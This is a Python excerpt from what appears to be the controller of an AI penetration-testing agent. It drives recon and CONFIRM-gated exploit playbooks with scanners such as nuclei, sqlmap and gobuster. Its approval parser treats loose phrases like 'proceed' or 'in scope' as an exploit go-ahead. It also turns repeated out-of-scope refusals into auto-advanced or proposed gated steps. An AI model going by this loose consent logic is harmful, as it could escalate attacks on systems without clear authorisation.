        tag = str(item.get("tag", "")).strip().lower()
        note = str(item.get("note", "")).strip()
        source = str(item.get("source", "")).strip()
        if not tag or tag in used_tags:
            continue
        # Never surface playbook bookkeeping placeholders as observations.
        if note.startswith("playbook step"):
            continue
        # Skip bookkeeping *_done tags when note is just "completed".
        if tag.endswith("_done") and note.endswith("completed"):
            continue
        # Dedupe: open_ports already covers the concrete port list.
        if tag == "ports" and has_open_ports:
            continue
        # dns_records duplicates the dns summary.
        if tag == "dns_records" and "dns" in used_tags:
            continue
        used_tags.add(tag)
        ref = f" ({source})" if source.startswith("obs-") else ""
        lines.append(f"- {tag}: {note}{ref}" if note else f"- {tag}{ref}")

    if not any(line.startswith("- ") for line in lines):
        for item in state.evidence_refs[-8:]:
            eid = str(item.get("id", "")).strip() or "?"
            cmd = str(item.get("command", "")).strip()
            excerpt = str(item.get("excerpt", "")).strip()
            lines.append(f"- {eid}: `{cmd}` → {excerpt[:200] or '(empty)'}")

    evidence_ids = [str(item.get("id", "")) for item in state.evidence_refs if item.get("id")]
    if evidence_ids:
        lines.append(f"Evidence refs: {', '.join(evidence_ids[-8:])}")

    done_tools = sorted(gated_tools_already_run(state))
    if done_tools:
        lines.append("Completed gated checks: " + ", ".join(done_tools))

    followups = suggest_gated_followups(state)
    if followups:
        lines.append("Likely next gated checks (require CONFIRM / operator y):")
        for item in followups:
            lines.append(f"- {item['tool']}: {item['note']}")
    else:
        if done_tools:
            lines.append("No further gated follow-ups suggested (prior gated checks already run).")
        else:
            lines.append("No gated follow-ups suggested from current evidence.")

    remaining_cmds = [
        cmd for cmd in state.executed_commands[-6:]
    ]
    if remaining_cmds:
        lines.append("Commands executed: " + "; ".join(remaining_cmds))
    return "\n".join(lines)


def partial_session_report(state: SessionState, *, reason: str) -> str:
    """Build a grounded partial report so the episode can end without inventing vulns."""
    return synthesize_recon_report(state, reason=reason or "partial / early stop")


def inconclusive_redirect_message(
    *,
    command: str,
    state: SessionState,
    playbooks: Sequence[dict[str, Any]],
    approved_targets: Iterable[str],
    phase: str = "recon",
) -> str:
    """Steer the model after empty tool output.

    In validation/Stage 2 prefer the next exploit recipe (hydra/sqlmap/…) over
    recon playbook leftovers like sslscan.
    """
    next_cmd = ""
    phase_l = (phase or "").strip().lower()
    if phase_l in {"validation", "exploit"}:
        next_cmd = (
            next_exploit_gated_command(state, approved_targets=approved_targets)
            or next_open_route_command(state, approved_targets=approved_targets)
            or ""
        )
    if not next_cmd:
        current = active_playbook(state, playbooks, approved_targets=approved_targets)
        hint = (
            playbook_next_hint(
                current,
                state,
                target=primary_assessment_target(approved_targets),
                approved_targets=approved_targets,
            )
            if current
            else None
        )
        next_cmd = str((hint or {}).get("example_command") or "").strip()
    parts = [
        f"[INCONCLUSIVE] `{command}` produced empty or non-advancing output.",
        "Do not repeat it.",
    ]
    if has_remote_approved_target(approved_targets) and is_local_only_command(command):
        parts.append(
            "Remote approved targets are in scope: local-only tools (ss/lsof/netstat) are low priority."
        )
    if next_cmd:
        if phase_l in {"validation", "exploit"}:
            parts.append(f"Propose action=run with this CONFIRM-gated exploit recipe instead: `{next_cmd}`")
        else:
            parts.append(f"Run this exact playbook next_step instead: `{next_cmd}`")
    else:
        parts.append("Emit a report action from session evidence now.")
    return " ".join(parts)


def resolve_duplicate_command(
    *,
    command: str,
    consecutive_duplicates: int,
    state: SessionState,
    playbooks: Sequence[dict[str, Any]],
    approved_targets: Iterable[str],
    policy_mode: str = "interactive",
    phase: str = "recon",
) -> LoopControl:
    """On duplicate proposals, auto-advance the playbook immediately (no FORBIDDEN spam).

    consecutive_duplicates is 1 on the first repeat (command already executed once),
    2 on the second consecutive identical proposal, etc.

    If a runnable playbook next_step exists, return auto_run on the *first* duplicate
    so the weak model cannot burn turns on DUPLICATE FORBIDDEN → ESCALATION dances.
    In validation, propose gated next steps (CONFIRM) instead of forcing a recon report.
    If nothing remains in recon, force an evidence-backed report.
    """
    approved = [str(item).strip() for item in approved_targets if str(item).strip()]
    in_validation = (phase or "").strip().lower() == "validation"
    # Prefer allowlisted auto steps across the queue (skips confirm / mixed gated).
    next_cmd = next_playbook_auto_command(
        state,
        playbooks,
        approved_targets=approved,
        policy_mode=policy_mode,
    ) or ""
    if next_cmd:
        return LoopControl(
            kind="auto_run",
            message=(
                f"[AUTOPILOT] Duplicate `{command}` ignored; "
                f"running next playbook step: `{next_cmd}`"
            ),
            auto_command=next_cmd,
        )

    if in_validation:
        current = active_playbook(state, playbooks, approved_targets=approved)
        hint = (
            playbook_next_hint(
                current,
                state,
                target=primary_assessment_target(approved),
                approved_targets=approved,
            )
            if current
            else None
        )
        next_gated = str((hint or {}).get("example_command") or "").strip()
        # Prefer recipe-backed validation order; skip missing binaries (testssl.sh).
        recipe_next = next_validation_gated_command(state, approved_targets=approved)
        if recipe_next:
            next_gated = recipe_next
        if next_gated and " ".join(next_gated.split()) not in state.executed_commands:
            rewritten, feedback = validate_or_rewrite_gated_command(
                next_gated, state, approved_targets=approved
            )
            if rewritten:
                next_gated = rewritten
                decision = policy_decision(next_gated, mode=policy_mode, approved_targets=approved)
                if decision.requires_confirmation:
                    extra = f" ({feedback})" if feedback else ""
                    return LoopControl(
                        kind="propose_confirm",
                        message=(
                            f"[VALIDATION] Duplicate `{command}` ignored; propose gated "
                            f"playbook step with CONFIRM: `{next_gated}`{extra}"
                        ),
                        auto_command=next_gated,
                    )
        # Prefer an unused gated playbook example or a suggested follow-up tool.
        gated_cmd = recipe_next or ""
        for book in playbooks:
            if gated_cmd:
                break
            if str(book.get("gate", "")).strip().lower() != "confirm" and str(book.get("id", "")) != "web_vuln_gated":
                continue
            gated_hint = playbook_next_hint(
                book,
                state,
                target=primary_assessment_target(approved),
                approved_targets=approved,
            )
            candidate = str((gated_hint or {}).get("example_command") or "").strip()
            if candidate and " ".join(candidate.split()) not in state.executed_commands:
                binary = command_binary(candidate)
                if binary in {"testssl.sh", "testssl"} and not tool_binary_available("testssl.sh"):
                    continue
                if binary and binary in _GATED_BINARY_NAMES and not tool_binary_available(binary):
                    continue
                gated_cmd = candidate
                break
        if not gated_cmd:
            followups = suggest_gated_followups(state)
            host = primary_assessment_target(approved) or "TARGET"
            tags = _finding_tags(state)
            origin = (
                (resolve_playbook_web_origin(approved, state) or "").rstrip("/")
                or None
            )
            if not origin:
                scheme, authority = assessment_http_authority(approved, state)
                auth = authority or host
                if auth and str(auth).split(":", 1)[0].lower() not in _SCHEME_ONLY_HOSTS:
                    origin = f"{scheme}://{auth}"
            if not origin or re.search(r"(?i)^https?://https?$", origin):
                origin = ""
            if followups:
                tool = str(followups[0].get("tool", "nuclei")).strip() or "nuclei"
                if tool == "nuclei" and origin:
                    gated_cmd = build_nuclei_scan(origin)
                elif tool == "gobuster" and origin:
                    gated_cmd = f"gobuster dir -u {origin} -w {_DEFAULT_DIR_WORDLIST}"
                elif tool == "sslscan":
                    tls_port = preferred_tls_scan_port(state, approved_targets=approved)
                    gated_cmd = build_sslscan_command(host, port=tls_port)
                elif tool in {"testssl", "testssl.sh"}:
                    if tool_binary_available("testssl.sh"):
                        gated_cmd = f"testssl.sh --fast {host}"
                    elif tool_binary_available("sslscan"):
                        tls_port = preferred_tls_scan_port(state, approved_targets=approved)
                        gated_cmd = build_sslscan_command(host, port=tls_port)
                elif tool not in {"nuclei", "gobuster"}:
                    gated_cmd = f"{tool} {host}"
            elif "tls_ports" in tags and tool_binary_available("sslscan"):
                tls_port = preferred_tls_scan_port(state, approved_targets=approved)
                gated_cmd = build_sslscan_command(host, port=tls_port)
            elif origin:
                gated_cmd = build_nuclei_scan(origin)
        if not gated_cmd:
            return LoopControl(
                kind="force_report",
                message=(
                    f"[VALIDATION] Duplicate `{command}` with no usable web origin "
                    "for gated follow-ups. Emitting evidence-backed recon report."
                ),
                report=synthesize_recon_report(
                    state,
                    reason="no usable web origin after duplicate",
                ),
            )
        rewritten, feedback = validate_or_rewrite_gated_command(
            gated_cmd, state, approved_targets=approved
        )
        if rewritten:
            gated_cmd = rewritten
        return LoopControl(
            kind="propose_confirm",
            message=(
                f"[VALIDATION] Duplicate `{command}` with no remaining auto step. "
                "Propose the next web_vuln_gated / gated follow-up; wait for CONFIRM. "
                "Do not emit a recon report."
                + (f" Hint: {feedback}" if feedback else "")
            ),
            auto_command=gated_cmd,
        )

    report = synthesize_recon_report(
        state,
        reason="playbook drained or no next auto step after duplicate; step budget preserved",
    )
    return LoopControl(
        kind="force_report",
        message=(
            f"[AUTOPILOT] Duplicate `{command}` with no remaining auto playbook step. "
            "Emitting evidence-backed recon report."
        ),
        report=report,
    )


def resolve_repeated_policy_block(
    *,
    command: str,
    consecutive_blocks: int,
    class_name: str,
    state: SessionState,
    playbooks: Sequence[dict[str, Any]],
    approved_targets: Iterable[str],
    policy_mode: str = "interactive",
    phase: str = "recon",
) -> LoopControl | None:
    """Escalate repeated identical out_of_scope / mode-hold refusals like duplicates.

    Returns None until the same refusal class has repeated enough times (>= 2).
    """
    if consecutive_blocks < 2:
        return None
    if class_name not in {"out_of_scope", "mode_hold", "gated"}:
        return None
    # Reuse duplicate resolver: auto-advance playbook or force report / propose confirm.
    return resolve_duplicate_command(
        command=command,
        consecutive_duplicates=consecutive_blocks,
        state=state,
        playbooks=playbooks,
        approved_targets=approved_targets,
        policy_mode=policy_mode,
        phase=phase,
    )


def operator_confirmed_exploit(text: str) -> bool:
    """True when the operator already gave an unambiguous exploit / validation go-ahead.

    Phrases that only ask to *wait* for confirmation do not count. A bare
    ``CONFIRM`` / ``yes exploit`` / ``go ahead and exploit`` style approval does.
    """
    lowered = (text or "").lower().strip()
    if not lowered:
        return False
    # Holding phrases always win: the operator has not approved exploitation yet.
    hold_markers = (
        "wait for my confirmation",
        "wait for confirmation",
        "wait before",
        "don't exploit",
        "do not exploit",
        "before exploit",
        "before exploiting",
        "don't attack",
        "do not attack",
        "no exploit",
        "no exploitation",
        "recon only",
        "recon-only",
        "reconnaissance only",
        "only recon",
    )
    if any(marker in lowered for marker in hold_markers):
        return False
    go_ahead = (
        "yes exploit",
        "yeah exploit",
        "go ahead and exploit",
        "go ahead exploit",
        "please exploit",
        "exploit them",
        "exploit it",
        "exploit this",
        "exploit the",
        "exploit in this",
        "try to exploit",
        "attempt exploit",
        "validate and exploit",
        "find vulnerabilities and exploit",
        "find vulnerability and exploit",
        "find vulns and exploit",
        "find vulns",
        "find vulnerabilities",
        "find exploit",
        "find exploits",
        "find and exploit",
        " pentest this",
        "pentest this",
        "penetration test",
        "run a pentest",
        "assess and exploit",
        "scan and exploit",
        "hack this",
        "break into",
        "confirm exploit",
        "i confirm",
        "you may exploit",
        "authorized to exploit",
        "proceed with exploit",
        "proceed to exploit",
        "go ahead and validate",
        "yes validate",
        "run the exploit",
        "start exploitation",
        "green light",
        "in scope",
        "you're approved",
        "you are approved",
        "approved to exploit",
        "approved for exploit",
        "approved —",
        "approved -",
        "proceed",
        "try everything",
        "try it all",
        "full authorization",
        "fully authorized",
        "authorization granted",
        "have at it",
        "knock yourself out",
    )
    # Note: bare "security assessment" is Stage 1 language — not an exploit go-ahead
    # and not full-campaign CONFIRM ALL (see operator_full_campaign_intent).
    if any(marker in lowered for marker in go_ahead):
        return True
    # Standalone "approved" (not "not approved" / "unapproved").
    if re.search(r"(?i)(?<!not )(?<!un)\bapproved\b", lowered) and "not approved" not in lowered:
        return True
    # Literal CONFIRM as a clear approval token (not part of "wait for confirmation").
    if re.search(r"(?i)(?<![a-z])confirm(?![a-z])", lowered):
        return True
    if re.fullmatch(r"y|yes|yep|yeah", lowered):
        return True
    return False


def operator_full_campaign_intent(text: str) -> bool:
    """True when a terse prompt means full Stage 1→2→3 campaign (CONFIRM ALL walk).

    Same hold phrases as ``operator_confirmed_exploit`` block this. Broader than
    bare ``y`` — used to auto-enable ``confirm_all_remaining`` for the recipe walk.
    """
    if not operator_confirmed_exploit(text):
        return False
    lowered = (text or "").lower().strip()
    # Bare y/yes/CONFIRM alone still needs per-tool or explicit CONFIRM ALL.
    if re.fullmatch(r"y|yes|yep|yeah|confirm", lowered):
        return False
    campaign_markers = (
        "exploit",
        "pentest",
        "penetration",
        "find vuln",
        "find vulnerabilit",
        "find exploit",
        "hack",
        "break into",
        "try everything",
        "try it all",
        "full authorization",
        "authorized to exploit",
        "proceed with exploit",
        "assess and exploit",
        "scan and exploit",
        "green light",
        "have at it",
        "knock yourself out",
    )
    # Bare "security assessment" is Stage 1 — not CONFIRM ALL campaign.
    return any(marker in lowered for marker in campaign_markers)


def validation_walk_max_steps(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
    operator_text: str = "",
    default: int = 8,
    environ: Mapping[str, str] | None = None,
) -> int:
    """Adaptive Stage 2 gated-walk budget (depth before breadth for full campaigns).

    N30: ``BLAZAR_WALK_BUDGET`` env sets a baseline (still clamped 4–20).
    N75: liberty dial may raise that baseline when matrix/N20 cells remain.
    """
    override = resolve_walk_budget_override(environ=environ)
    approved = list(approved_targets or ())
    if override is not None:
        # Env baseline; N75 may still raise when matrix/N20 cells remain.
        steps = int(override)
        try:
            from blazar_core.liberty_dial import apply_walk_liberty

            steps = apply_walk_liberty(
                steps,
                state,
                approved_targets=approved,
                environ=environ,
                cap=20,
            )
        except Exception:  # noqa: BLE001
            pass
        return clamp_budget(steps, default=default)
    steps = max(_BUDGET_MIN, int(default))
    full = operator_full_campaign_intent(operator_text) or state.confirm_all_remaining
    if full or state.exploit_phase_approved:
        steps = max(steps, 14)
    profile = resolve_attack_profile(operator_text, state=state, environ=environ)
    # Cheap attack profile: tighter walk (Access-bearing first; pad deferred).
    if profile == "cheap":
        steps = min(steps, 12)
    # N31 deep / CONFIRM ALL: push walk budget toward cap 20 for surface-first dig.
    if profile == "deep" or state.confirm_all_remaining:
        steps = max(steps, 20)
    sync_app_class_and_hypotheses(state, approved_targets=approved)
    cls = infer_app_class(state)
    if cls in {"dvwa", "graphql", "rest_api", "weblogic"}:
        steps = max(steps, 16)
    if cls == "redis" or operator_redis_focus(approved):
        steps = max(steps, 10)
    # More seeded modules → more budget (cap 20).
    seeded = [
        e
        for e in extract_session_paths(state)
        if "vulnerabilit" in e.get("path", "").lower()
        or path_looks_like_login(e.get("path", ""))
        or "graphql" in e.get("path", "").lower()
    ]
    if len(seeded) >= 3:
        steps = max(steps, 14 + min(4, len(seeded) - 2))
    # N41: dynamic walk budget from pending evidence-backed matrix under deep —
    # do not auto-finish mid-surface when uncovered cells remain.
    deepish = profile == "deep" or bool(state.confirm_all_remaining)
    if deepish:
        try:
            from blazar_core.coverage_matrix import (
                dynamic_walk_budget_for_pending,
                force_seed_coverage_matrix,
                matrix_stats,
            )

            force_seed_coverage_matrix(state, approved_targets=approved)
            stats = matrix_stats(state)
            pending = int(stats.get("uncovered_evidence") or 0) + int(
                stats.get("surface_pending") or 0
            )
            steps = dynamic_walk_budget_for_pending(
                pending, base=steps, deep=True, cap=20
            )
        except Exception:  # noqa: BLE001 — fail-open to prior budget
            pass
    # N75 liberty dial: raise walk room when matrix/N20 cells remain
    # (may lift env BLAZAR_WALK_BUDGET toward cap; never above 20).
    try:
        from blazar_core.liberty_dial import apply_walk_liberty

        steps = apply_walk_liberty(
            steps,
            state,
            approved_targets=approved,
            environ=environ,
            cap=20,
        )
    except Exception:  # noqa: BLE001 — fail-open to prior budget
        pass
    return clamp_budget(steps, default=default)


def explicit_recon_hold(text: str) -> bool:
    """True only when the operator explicitly holds exploitation / requests recon-only.

    Unlike ``detect_operator_mode``, this does *not* default every casual line to
    recon_only — so validation can persist across follow-up operator messages.
    """
    lowered = (text or "").lower().strip()
    if not lowered:
        return False
    markers = (
        "wait for my confirmation",
        "wait for confirmation",
        "wait before",
        "don't exploit",
        "do not exploit",
        "before exploit",
        "before exploiting",
        "don't attack",
        "do not attack",
        "no exploit",
        "no exploitation",
        "recon only",
        "recon-only",
        "reconnaissance only",
        "only recon",
        "read-only recon",
        "readonly recon",
        "stop validation",
        "stay in recon",
        "back to recon",
    )
    return any(marker in lowered for marker in markers)


def detect_operator_mode(text: str, *, cli_mode: str | None = None) -> str:
    """Resolve session mode from an explicit flag or casual operator phrasing.

    Default (no phrase, no CLI) is ``recon_only``. Blocking CLI modes always win.
    An unambiguous exploit go-ahead may unlock ``normal`` unless a hold phrase
    or blocking CLI mode is present.
    """
    lowered = (text or "").lower()
    recon_markers = (
        "recon only",
        "recon-only",
        "reconnaissance only",
        "only recon",
        "read-only recon",
        "readonly recon",
        "no exploit",
        "no exploitation",
    )
    wait_markers = (
        "wait for my confirmation",
        "wait for confirmation",
        "wait before",
        "don't exploit",
        "do not exploit",
        "before exploit",
        "before exploiting",
        "don't attack",
        "do not attack",
    )
    if any(marker in lowered for marker in recon_markers):
        phrase_mode = "recon_only"
    elif any(marker in lowered for marker in wait_markers):
        phrase_mode = "wait_before_exploit"
    elif operator_confirmed_exploit(text):
        phrase_mode = "normal"
    else:
        phrase_mode = "recon_only"

    if not cli_mode:
        return phrase_mode
    normalized = str(cli_mode).strip().lower().replace("-", "_")
    if normalized not in OPERATOR_MODES:
        return phrase_mode
    if mode_blocks_gated(normalized):
        return normalized
    if mode_blocks_gated(phrase_mode):
        return phrase_mode
    return normalized


def mode_blocks_gated(mode: str) -> bool:
    return mode in {"recon_only", "wait_before_exploit"}


def findings_summary(state: SessionState, *, limit: int = 12) -> str:
    """Short operator-facing summary used before the post-recon exploit offer.

    Stage 2 proof tags (CSRF/XSS/auth/sqlmap) are listed first so they are not
    crowded out by early recon rows.
    """
    lines: list[str] = []
    seen: set[str] = set()
    seen_tags: set[str] = set()
    priority_tags = (
        "csrf_confirmed",
        "xss_confirmed",
        "auth_access_proof",
        "auth_proven",
        "sqli_confirmed",
        "access_proof",
        "sqlmap_inconclusive",
        "sqlmap_negative",
        "csrf_tested",
        "xss_tested",
        "sqlmap_tested",
    )
    has_open_ports = any(
        str(item.get("tag", "")).strip().lower() == "open_ports"
        and not str(item.get("note", "")).startswith("playbook step")
        for item in state.findings
    )

    def emit(item: dict[str, Any]) -> bool:
        tag = str(item.get("tag", "")).strip() or "finding"
        note = str(item.get("note", "")).strip()
        tag_l = tag.lower()
        key = f"{tag}:{note}"
        if key in seen:
            return False
        if note.startswith("playbook step"):
            return False
        if tag_l == "ports" and has_open_ports:
            return False
        if tag_l in _STRUCTURAL_FINDING_TAGS and tag_l in seen_tags:
            return False
        # access_proof is multi-row — allow several distinct notes.
        if tag_l == "access_proof":
            pass
        elif tag_l in seen_tags and tag_l not in {
            "access_proof",
            "exploit_signal",
            "csrf_confirmed",
            "xss_confirmed",
        }:
            return False
        seen.add(key)
        seen_tags.add(tag_l)
        lines.append(f"- {tag}: {note}" if note else f"- {tag}")
        return True

    prioritized = [
        item
        for item in state.findings
        if str(item.get("tag", "")).strip().lower() in priority_tags
    ]
    rest = [
        item
        for item in state.findings
        if str(item.get("tag", "")).strip().lower() not in priority_tags
    ]
    for item in prioritized + rest:
        emit(item)
        if len(lines) >= limit:
            break
    if not lines:
        lines.append("- (no structured findings yet; see the report above)")
    assets = [str(item.get("name", "")).strip() for item in state.assets if item.get("name")]
    if assets:
        lines.append(f"- assets in session: {', '.join(assets[:6])}")
    return "\n".join(lines)


def load_playbook(path: Path | None = None) -> dict[str, Any]:
    playbook_path = path or DEFAULT_PLAYBOOK_PATH
    raw = json.loads(playbook_path.read_text(encoding="utf-8"))
    if not isinstance(raw, dict) or not isinstance(raw.get("steps"), list):
        raise ValueError(f"invalid playbook at {playbook_path}")
    return raw


def playbook_path_for_id(playbook_id: str) -> Path:
    key = str(playbook_id).strip().lower().replace("-", "_")
    if key.endswith(".json"):
        key = Path(key).stem
    path = PLAYBOOKS_DIR / f"{key}.json"
    if not path.exists():
        raise FileNotFoundError(f"unknown playbook id: {playbook_id}")
    return path


def list_playbook_ids() -> list[str]:
    return sorted(path.stem for path in PLAYBOOKS_DIR.glob("*.json"))


def infer_target_kind(value: str) -> str:
    """Classify a scope token as url, ip, or hostname for playbook selection."""
    text = (value or "").strip()
    if not text:
        return "hostname"
    lowered = text.lower()
    if lowered.startswith("http://") or lowered.startswith("https://"):
        return "url"
    parsed = parse_scope_token(text)
    host = parsed.get("host") or text
    host = host.strip().strip("[]")
    # Non-web focus ports (e.g. Redis :6379) → network/service playbooks.
    if parsed.get("port") == "6379" and not parsed.get("scheme"):
        return "ip"
    if host in {"localhost", "127.0.0.1", "::1"} or _IPV4_RE.match(host) or (
        ":" in host and _IPV6_RE.match(host)
    ):
        return "ip"
    if "." in host and not host.replace(".", "").isdigit():
        # bare hostname / FQDN — prefer web recon unless operator asks for network
        return "hostname"
    return "hostname"


def select_playbook_ids(
    text: str = "",
    *,
    targets: Iterable[str] = (),
    explicit: str | Path | None = None,
) -> list[str]:
    """Choose one or more playbooks from --playbook, phrases, and target kinds.

    Returns ordered unique ids (recon books before mixed/gated). Gated web_vuln is
    appended as a *proposal* playbook when the operator asks for vulns/validation —
    the runtime still blocks execution without CONFIRM.
    """
    if explicit is not None:
        explicit_text = str(explicit).strip()
        if explicit_text:
            path = Path(explicit_text)
            if path.suffix.lower() == ".json" and path.exists():
                loaded = load_playbook(path)
                return [str(loaded.get("id") or path.stem)]
            return [playbook_path_for_id(explicit_text).stem]

    lowered = (text or "").lower()
    selected: list[str] = []

    def add(playbook_id: str) -> None:
        if playbook_id not in selected:
            selected.append(playbook_id)

    if any(marker in lowered for marker in ("network recon", "port scan", "host discovery", "service scan", "os fingerprint", "ssh", "open ports")):
        add("network_recon")
    if any(
        marker in lowered
        for marker in (
            "web recon",
            "website",
            "web app",
            "http",
            "https",
            "whatweb",
            "fingerprint the site",
            "owasp",
            "assessment",
        )
    ):
        add("web_recon")
    if any(marker in lowered for marker in ("tls", "ssl", "certificate", "cipher", "https hardening", "testssl", "sslscan")):
        add("infra_checks")
    wants_vuln = any(
        marker in lowered
        for marker in (
            "vulnerabilit",
            "vuln scan",
            "find issues",
            "find vulns",
            "nuclei",
            "sqlmap",
            " pentest",
            "penetration",
            "validate findings",
            "owasp",
            "exploit",
        )
    )
    if wants_vuln:
        add("web_recon")
        add("web_vuln_gated")
        add("web_exploit_gated")
    if any(
        marker in lowered
        for marker in ("ssh", "bruteforce ssh", "ssh login", "service exploit", "non-web")
    ):
        add("network_recon")
        add("service_exploit_gated")
    # General assessments may include non-web listeners (SSH) alongside web.
    if "assessment" in lowered or "pentest" in lowered or "penetration" in lowered:
        add("network_recon")
        add("service_exploit_gated")

    target_list = [str(item).strip() for item in targets if str(item).strip()]
    # Redis / non-web focus ports from host:port tokens.
    focus = scope_focus_ports(target_list)
    if "6379" in focus or "redis" in lowered:
        add("network_recon")
        add("service_exploit_gated")
    if any(marker in lowered for marker in ("redis", "ftp", "mysql", "database service")):
        add("network_recon")
        add("service_exploit_gated")

    kinds = {infer_target_kind(item) for item in target_list}
    if "url" in kinds:
        add("web_recon")
    if "ip" in kinds and "web_recon" not in selected:
        add("network_recon")
    if "hostname" in kinds and not selected:
        add("web_recon")

    if not selected:
        if any(infer_target_kind(item) == "ip" for item in target_list):
            add("network_recon")
        else:
            add("web_recon")
    return reorder_playbook_queue(selected)


def load_playbooks(ids: Sequence[str]) -> list[dict[str, Any]]:
    return [load_playbook(playbook_path_for_id(playbook_id)) for playbook_id in ids]


def active_playbook(
    state: SessionState,
    playbooks: Sequence[dict[str, Any]],
    *,
    approved_targets: Iterable[str] | None = None,
) -> dict[str, Any] | None:
    """Return the first playbook with remaining steps, preferring state.playbook_id."""
    if not playbooks:
        return None
    by_id = {str(item.get("id", "")): item for item in playbooks if isinstance(item, dict)}
    order = list(state.playbook_queue) if state.playbook_queue else [str(item.get("id", "")) for item in playbooks]
    if state.playbook_id and state.playbook_id not in order:
        order.insert(0, state.playbook_id)
    for playbook_id in order:
        playbook = by_id.get(playbook_id)
        if playbook and playbook_remaining_steps(playbook, state, approved_targets=approved_targets):
            return playbook
    return playbooks[0]


def suggest_gated_followups(state: SessionState) -> list[dict[str, str]]:
    """Name CONFIRM-only next steps when recon findings support web validation.

    Already-run gated tools (executed commands or *_done / content_paths tags)
    are omitted so reports do not re-suggest gobuster/nuclei as if undone.
    """
    tags = _finding_tags(state)
    already = gated_tools_already_run(state)
    suggestions: list[dict[str, str]] = []
    if not _TOOL_AVAIL_CACHE:
        refresh_tool_availability()
    avail = {name: tool_binary_available(name) for name in _GATED_BINARY_NAMES}

    def add(tool: str, note: str, *, gate: str = "confirm") -> None:
        if tool in already:
            return
        if not tool_binary_available(tool):
            return
        if any(item.get("tool") == tool for item in suggestions):
            return
        suggestions.append({"tool": tool, "gate": gate, "note": note})

    if tags & {"directory_listing", "index_of"}:
        add(
            "gobuster",
            "Index of / / directory listing seen — content discovery next (CONFIRM)",
        )
        add("feroxbuster", "Alternate recursive content discovery (CONFIRM)")
    webby = tags & {"web_fingerprint", "tech_stack", "web_stack", "open_ports", "ports", "dns"}
    if webby:
        add(
            "nuclei",
            "After Stage 2 approve: Stage-2-auto (no per-tool CONFIRM); nuclei -u https://HOST -severity medium,high -silent",
            gate="stage2_auto",
        )
    if tags & {"web_fingerprint", "tech_stack", "web_stack"} and not (
        tags & {"directory_listing", "index_of"}
    ):
        add("gobuster", "Content discovery proposal only")
    if webby and "nikto_done" not in tags and "nikto_hits" not in tags:
        add("nikto", "Web misconfig / interesting files probe (CONFIRM)")
    if tags & {"tls_ports"} or (
        tags & {"ports", "open_ports"}
        and any("443" in str(item.get("note", "")) for item in state.findings)
    ):
        if "tls_review" not in tags:
            add("sslscan", "TLS review is gated because scans can be noisy; prefer over testssl.sh")
        if avail.get("testssl.sh") and not avail.get("sslscan") and "tls_review" not in tags:
            add("testssl.sh", "Deep TLS review (CONFIRM); binary is installed")
    elif tags & {"ports", "open_ports"} and "tls_review" not in tags:
        add("sslscan", "Optional TLS review if HTTPS is in scope")
    return suggestions[:4]


def _finding_tags(state: SessionState) -> set[str]:
    tags: set[str] = set()
    for item in state.findings:
        tag = str(item.get("tag", "")).strip().lower()
        if tag:
            tags.add(tag)
    return tags


def _step_satisfied(step: dict[str, Any], state: SessionState) -> bool:
    step_id = str(step.get("id", "")).strip()
    if step_id and step_id in state.completed_steps:
        return True
    tags = _finding_tags(state)
    skip_if = {str(tag).lower() for tag in step.get("skip_if_findings", []) if str(tag).strip()}
    return bool(skip_if and skip_if & tags)


def _step_requirements_met(step: dict[str, Any], state: SessionState) -> bool:
    """Steps with require_findings / requires_ports only become runnable when met."""
    required = {str(tag).lower() for tag in step.get("require_findings", []) if str(tag).strip()}
    if required and not required.issubset(_finding_tags(state)):
        return False
    required_ports = {str(p) for p in step.get("requires_ports", []) if str(p).strip()}
    if required_ports and not (required_ports & observed_open_port_numbers(state)):
        return False
    return True


def playbook_remaining_steps(
    playbook: dict[str, Any],
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> list[dict[str, Any]]:
    remote = has_remote_approved_target(approved_targets or ())
    remaining: list[dict[str, Any]] = []
    for step in playbook.get("steps", []):
        if not isinstance(step, dict):
            continue
        if _step_satisfied(step, state):
            continue
        # Local-only steps (ss/lsof) do not apply when assessing a remote host.
        if remote and _step_is_local_only(step):
            continue
        # R4: arp-scan LAN discovery only when SCOPE has private IP/CIDR.
        step_id = str(step.get("id", "")).strip().lower()
        hints = [str(tool).strip().lower() for tool in step.get("tool_hints", []) if str(tool).strip()]
        if (
            step_id in {"lan_arp_discovery", "lan_discovery"}
            or "arp-scan" in hints
        ) and not has_lan_scope(approved_targets or ()):
            continue
        # Conditional follow-ups (e.g. HTTPS whatweb) wait until prerequisites exist;
        # if prerequisites never appear, the step is simply omitted.
        if not _step_requirements_met(step, state):
            continue
        # Skip gated steps whose binaries are not installed (e.g. testssl.sh).
        hints = [str(tool).strip() for tool in step.get("tool_hints", []) if str(tool).strip()]
        if hints and _step_is_confirm_gated(step, playbook):
            if all(
                h in _GATED_BINARY_NAMES or h in {"testssl", "testssl.sh"}
                for h in hints
            ) and not any(
                tool_binary_available("testssl.sh" if h in {"testssl", "testssl.sh"} else h)
                for h in hints
            ):
                continue
        remaining.append(step)
    return remaining


def playbook_next_hint(
    playbook: dict[str, Any],
    state: SessionState,
    *,
    target: str | None = None,
    approved_targets: Iterable[str] | None = None,
) -> dict[str, Any] | None:
    remaining = playbook_remaining_steps(playbook, state, approved_targets=approved_targets)
    if not remaining:
        return None
    step = dict(remaining[0])
    host = (target or "").strip()
    example = str(step.get("example_command", ""))
    if host and "TARGET" in example:
        example = example.replace("TARGET", host)
    # path_probe steps: fill /PATH from top content_paths when present.
    if "/PATH" in example or example.endswith("PATH"):
        top = prioritize_content_paths(
            state, limit=1, approved_targets=approved_targets
        )
        if top:
            example = example.replace("/PATH", top[0]).replace("PATH", top[0].lstrip("/"))
        else:
            # No concrete path yet — skip advertising a literal PATH placeholder.
            if len(remaining) > 1:
                step = dict(remaining[1])
                example = str(step.get("example_command", ""))
                if host and "TARGET" in example:
                    example = example.replace("TARGET", host)
            else:
                return None
    step["example_command"] = example
    step["remaining_count"] = len(remaining)
    step["playbook_id"] = playbook.get("id")
    step["playbook_gate"] = playbook.get("gate", step.get("gate", "auto"))
    if has_remote_approved_target(approved_targets or ()) or (host and not is_loopback_host(host)):
        step["remote_target"] = True
        step["avoid_local_tools"] = sorted(_LOCAL_ONLY_BINARIES)
    return step


def playbook_is_auto_gated(playbook: dict[str, Any] | None) -> bool:
    """True when the playbook is fully auto (not confirm-only).

    Mixed playbooks (e.g. infra_checks) still expose auto steps via
    ``next_playbook_auto_command``; this helper is for whole-book autopilot UX.
    """
    if not playbook:
        return False
    gate = str(playbook.get("gate", "auto")).strip().lower()
    return gate in {"", "auto", "mixed"}


